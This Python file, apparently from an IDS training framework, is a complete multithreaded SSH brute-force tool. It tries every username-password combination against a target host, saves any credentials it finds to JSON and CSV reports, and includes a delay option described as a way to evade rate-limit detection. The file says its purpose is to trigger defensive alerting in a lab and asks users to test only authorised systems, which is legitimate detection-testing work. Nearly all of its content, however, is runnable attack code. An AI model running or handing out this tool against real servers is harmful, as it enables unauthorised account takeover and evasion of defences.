"""
ssh_brute.py - SSH Credential Brute-Force Simulator
Part of: Lightweight Python IDS/IPS & Threat Simulation Framework
Role: Red Team | Layer: Application (L7)  Authentication

Purpose in the framework:
    Simulates a real-world credential-stuffing / dictionary attack against an
    SSH service. Designed to trigger the Blue Team's alert_logger and
    firewall_hardening modules when the IDS detects repeated authentication
    failures from the same source IP.

Usage:
    python ssh_brute.py --target 10.0.0.4 --userlist users.txt --wordlist passwords.txt
    python ssh_brute.py --target 10.0.0.4 --userlist users.txt --wordlist passwords.txt
                        --port 2222 --threads 5 --delay 0.5 --output ./reports
"""

import argparse
import csv
import json
import logging
import queue
import re
import socket
import sys
import threading
import time
from datetime import datetime, timezone
from pathlib import Path
from typing import NamedTuple

import paramiko


# Logging setup

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    datefmt="%Y-%m-%dT%H:%M:%S",
)
logger = logging.getLogger(__name__)

# Suppress verbose paramiko transport noise
logging.getLogger("paramiko").setLevel(logging.CRITICAL)



# Data structures

class Credential(NamedTuple):
    username: str
    password: str

class AttemptResult(NamedTuple):
    credential: Credential
    success: bool
    error: str



# Input validation
def validate_ip(ip: str) -> str:
    """Strict IPv4 validation  no shell metacharacters allowed."""
    pattern = re.compile(r"^\d{1,3}(\.\d{1,3}){3}$")
    if not pattern.match(ip):
        logger.error("Invalid IP address: '%s'", ip)
        sys.exit(1)
    if any(int(o) > 255 for o in ip.split(".")):
        logger.error("IP octet out of range: '%s'", ip)
        sys.exit(1)
    return ip



def validate_port(port: int) -> int:
    if not 1 <= port <= 65535:
        logger.error("Invalid port: %d", port)
        sys.exit(1)
    return port


def load_wordlist(path_str: str, label: str) -> list[str]:
    """
    Filters blank lines and comment lines (starting with #).
    """
    path = Path(path_str)
    if not path.exists():
        logger.error("%s file not found: %s", label, path)
        sys.exit(1)
    if not path.is_file():
        logger.error("%s path is not a file: %s", label, path)
        sys.exit(1)
    entries = [
        line.strip()
        for line in path.read_text(encoding="utf-8", errors="replace").splitlines()
        if line.strip() and not line.startswith("#")
    ]
    if not entries:
        logger.error("%s file is empty: %s", label, path)
        sys.exit(1)
    logger.info("Loaded %d entries from %s (%s)", len(entries), label, path)
    return entries



# SSH attempt logic
def attempt_ssh(
    ip: str,
    port: int,
    credential: Credential,
    timeout: float,
) -> AttemptResult:
    """
    Returns a structured result instead of printing directly,
    allowing thread-safe aggregation by the orchestrator.
    """
    client = paramiko.SSHClient()
    # AutoAddPolicy is intentional here  we are the attacker, not verifying trust.
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(
            ip,
            port=port,
            username=credential.username,
            password=credential.password,
            timeout=timeout,
            banner_timeout=timeout,
            auth_timeout=timeout,
            look_for_keys=False,   
            allow_agent=False,      
        )
        return AttemptResult(credential=credential, success=True, error="")
    except paramiko.AuthenticationException:
        return AttemptResult(credential=credential, success=False, error="auth_failed")
    except paramiko.ssh_exception.NoValidConnectionsError:
        return AttemptResult(credential=credential, success=False, error="connection_refused")
    except (socket.timeout, socket.error):
        return AttemptResult(credential=credential, success=False, error="timeout")
    except paramiko.SSHException as exc:
        return AttemptResult(credential=credential, success=False, error=f"ssh_error:{exc}")
    except Exception as exc:  # noqa: BLE001
        return AttemptResult(credential=credential, success=False, error=f"unexpected:{exc}")
    finally:
        client.close()



# Worker thread
def _worker(
    ip: str,
    port: int,
    timeout: float,
    delay: float,
    job_queue: "queue.Queue[Credential | None]",
    result_queue: "queue.Queue[AttemptResult]",
    stop_event: threading.Event,
    lockout_threshold: int,
) -> None:
    """
    Multiple workers consume from a shared queue (thread-safe by design).
    """
    consecutive_errors = 0

    while not stop_event.is_set():
        try:
            credential = job_queue.get(timeout=1.0)
        except queue.Empty:
            continue

        if credential is None: # Poison pill  signal to exit
            job_queue.task_done()
            break

        result = attempt_ssh(ip, port, credential, timeout)
        result_queue.put(result)
        job_queue.task_done()

        if result.error in ("connection_refused", "timeout"):
            consecutive_errors += 1
            if consecutive_errors >= lockout_threshold:
                logger.warning(
                    "[Thread %s] %d consecutive connection errors "
                    "possible IP lockout or host unreachable. Pausing worker.",
                    threading.current_thread().name,
                    consecutive_errors,
                )
                stop_event.set()
                break
            time.sleep(delay * 3) # Back off on connection errors
        else:
            consecutive_errors = 0
            time.sleep(delay) #  Configurable inter-attempt delay



# Report exporter
def export_report(
    results: list[AttemptResult],
    target: str,
    port: int,
    start_time: datetime,
    output_dir: Path,
) -> Path:
    output_dir.mkdir(parents=True, exist_ok=True)
    timestamp = start_time.strftime("%Y%m%dT%H%M%SZ")
    target_safe = target.replace(".", "-")

    successes = [r for r in results if r.success]
    failures = [r for r in results if not r.success]
    error_breakdown: dict[str, int] = {}
    for r in failures:
        error_breakdown[r.error] = error_breakdown.get(r.error, 0) + 1

    report: dict = {
        "metadata": {
            "tool": "ssh_brute",
            "target": f"{target}:{port}",
            "scan_start": start_time.isoformat(),
            "scan_end": datetime.now(timezone.utc).isoformat(),
        },
        "summary": {
            "total_attempts": len(results),
            "successful": len(successes),
            "failed": len(failures),
            "error_breakdown": error_breakdown,
        },
        "found_credentials": [
            {"username": r.credential.username, "password": r.credential.password}
            for r in successes
        ],
    }

    json_path = output_dir / f"ssh_brute_{target_safe}_{timestamp}.json"
    json_path.write_text(json.dumps(report, indent=2), encoding="utf-8")
    logger.info("JSON report saved: %s", json_path)
    if successes:
        csv_path = output_dir / f"found_credentials_{target_safe}_{timestamp}.csv"
        with csv_path.open("w", newline="", encoding="utf-8") as f:
            writer = csv.writer(f)
            writer.writerow(["username", "password"])
            for r in successes:
                writer.writerow([r.credential.username, r.credential.password])

        logger.info("Credentials CSV saved: %s", csv_path)

    return json_path



# Orchestrator

def run_brute_force(
    target: str,
    port: int,
    usernames: list[str],
    passwords: list[str],
    threads: int,
    timeout: float,
    delay: float,
    stop_on_success: bool,
    output_dir: Path,
    lockout_threshold: int,
) -> None:
    """
    Builds the Cartesian product (user × password) as a queue consumed by
    N worker threads, then collects results and exports the final report.
    """
    total_combinations = len(usernames) * len(passwords)
    logger.info(
        "Starting SSH brute-force - target=%s:%d | users=%d | passwords=%d | "
        "combinations=%d | threads=%d",
        target, port, len(usernames), len(passwords), total_combinations, threads,
    )

    job_queue: queue.Queue[Credential | None] = queue.Queue()
    result_queue: queue.Queue[AttemptResult] = queue.Queue()
    stop_event = threading.Event()

    # Populate the job queue
    for username in usernames:
        for password in passwords:
            job_queue.put(Credential(username=username, password=password))

    # Poison pills  one per worker to signal shutdown
    for _ in range(threads):
        job_queue.put(None)

    start_time = datetime.now(timezone.utc)
    all_results: list[AttemptResult] = []

    # Launch worker threads
    worker_threads: list[threading.Thread] = []
    for i in range(threads):
        t = threading.Thread(
            target=_worker,
            args=(target, port, timeout, delay, job_queue, result_queue, stop_event, lockout_threshold),
            name=f"BruteWorker-{i}",
            daemon=True,
        )
        worker_threads.append(t)
        t.start()

    # Drain the result queue while workers run
    finished_workers = 0
    while finished_workers < threads:
        try:
            result = result_queue.get(timeout=0.5)
            all_results.append(result)

            if result.success:
                logger.warning(
                    "*** CREDENTIALS FOUND *** %s:%s",
                    result.credential.username,
                    result.credential.password,
                )
                if stop_on_success:
                    logger.info("--stop-on-success set  signalling all workers to stop.")
                    stop_event.set()
            else:
                logger.debug(
                    "Failed %s:%s (%s)",
                    result.credential.username,
                    result.credential.password,
                    result.error,
                )
        except queue.Empty:
            # Check if all threads have exited
            if all(not t.is_alive() for t in worker_threads):
                finished_workers = threads

    for t in worker_threads:
        t.join(timeout=5.0)

    found_count = sum(1 for r in all_results if r.success)
    logger.info(
        "Brute-force complete  attempts: %d | found: %d",
        len(all_results),
        found_count,
    )
    export_report(all_results, target, port, start_time, output_dir)



# CLI entry point

def _parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Red Team  SSH Brute-Force Simulator",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Examples:\n"
            "  python ssh_brute.py --target 10.0.0.4 --userlist users.txt "
            "--wordlist passwords.txt\n"
            "  python ssh_brute.py --target 10.0.0.4 --userlist users.txt "
            "--wordlist rockyou.txt --threads 10 --delay 0.3 --stop-on-success\n\n"
            "WARNING: Only use against systems you own or have explicit written permission to test."
        ),
    )
    parser.add_argument("--target", required=True, help="Target IP address")
    parser.add_argument("--port", type=int, default=22, help="SSH port (default: 22)")
    parser.add_argument("--userlist", required=True, help="Path to username wordlist file")
    parser.add_argument("--wordlist", required=True, help="Path to password wordlist file")
    parser.add_argument(
        "--threads",
        type=int,
        default=4,
        help="Number of concurrent threads (default: 4)",
    )
    parser.add_argument(
        "--timeout",
        type=float,
        default=3.0,
        help="SSH connection timeout in seconds (default: 3.0)",
    )
    parser.add_argument(
        "--delay",
        type=float,
        default=0.1,
        help="Delay between attempts per thread in seconds (default: 0.1). "
             "Increase to evade rate-limit detection.",
    )
    parser.add_argument(
        "--stop-on-success",
        action="store_true",
        help="Stop all threads immediately after first valid credential is found.",
    )
    parser.add_argument(
        "--output",
        default="./reports",
        help="Output directory for reports (default: ./reports)",
    )
    parser.add_argument(
        "--lockout-threshold",
        type=int,
        default=5,
        help="Consecutive connection errors before worker pauses (default: 5). "
             "Prevents hammering when target IP is blocked.",
    )
    return parser.parse_args()


if __name__ == "__main__":
    args = _parse_args()

    target = validate_ip(args.target)
    port = validate_port(args.port)
    usernames = load_wordlist(args.userlist, "userlist")
    passwords = load_wordlist(args.wordlist, "wordlist")

    run_brute_force(
        target=target,
        port=port,
        usernames=usernames,
        passwords=passwords,
        threads=args.threads,
        timeout=args.timeout,
        delay=args.delay,
        stop_on_success=args.stop_on_success,
        output_dir=Path(args.output),
        lockout_threshold=args.lockout_threshold,
    )
